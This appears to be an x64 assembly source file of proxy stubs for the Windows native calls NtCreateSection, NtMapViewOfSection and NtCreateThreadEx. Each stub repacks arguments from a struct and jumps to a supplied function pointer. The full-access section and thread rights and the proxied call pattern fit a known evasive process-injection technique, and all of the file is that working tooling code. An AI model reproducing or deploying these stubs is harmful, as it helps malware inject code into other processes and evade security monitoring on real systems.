bits 64
default rel

section .text

global ProxyNtCreateSection
global ProxyNtMapViewOfSection
global ProxyNtCreateThreadEx

ProxyNtCreateSection:

    push rsi
    mov  rsi, rcx

    mov  rax, [rsi]

    mov  rcx, [rsi + 0x08]
    mov  rdx, 0x0F001F         ; SECTION_ALL_ACCESS
    xor  r8,  r8
    mov  r9,  [rsi + 0x10]

    xor  r10, r10
    mov  r10d, [rsi + 0x18]
    mov  [rsp + 0x30], r10

    xor  r11, r11
    mov  r11d, [rsi + 0x1C]
    mov  [rsp + 0x38], r11

    xor  r10, r10
    mov  [rsp + 0x40], r10

    pop  rsi
    jmp  rax


ProxyNtMapViewOfSection:

    push rsi
    mov  rsi, rcx

    mov  rax, [rsi]

    mov  rcx, [rsi + 0x08]
    mov  rdx, [rsi + 0x10]
    mov  r8,  [rsi + 0x18]
    xor  r9, r9

    xor  r10, r10
    mov  [rsp + 0x30], r10
    mov  [rsp + 0x38], r10

    mov  r11, [rsi + 0x20]
    mov  [rsp + 0x40], r11

    xor  r11, r11
    mov  r11, [rsi + 0x28]
    mov  [rsp + 0x48], r11

    xor  r11, r11
    mov  [rsp + 0x50], r11

    xor  r11, r11
    mov  r11, [rsi + 0x2C]
    mov  [rsp + 0x58], r11

    pop  rsi
    jmp  rax


ProxyNtCreateThreadEx:

    push rsi
    mov  rsi, rcx

    mov  rax, [rsi]

    mov  rcx, [rsi + 0x08]
    mov  rdx, 0x1FFFFF        ; THREAD_ALL_ACCESS
    xor  r8, r8
    mov  r9, [rsi + 0x10]

    mov  r10, [rsi + 0x18]
    mov  [rsp + 0x30], r10

    xor  r11, r11
    mov  [rsp + 0x38], r11
    mov  [rsp + 0x40], r11
    mov  [rsp + 0x48], r11
    mov  [rsp + 0x50], r11
    mov  [rsp + 0x58], r11
    mov  [rsp + 0x60], r11

    pop  rsi
    jmp  rax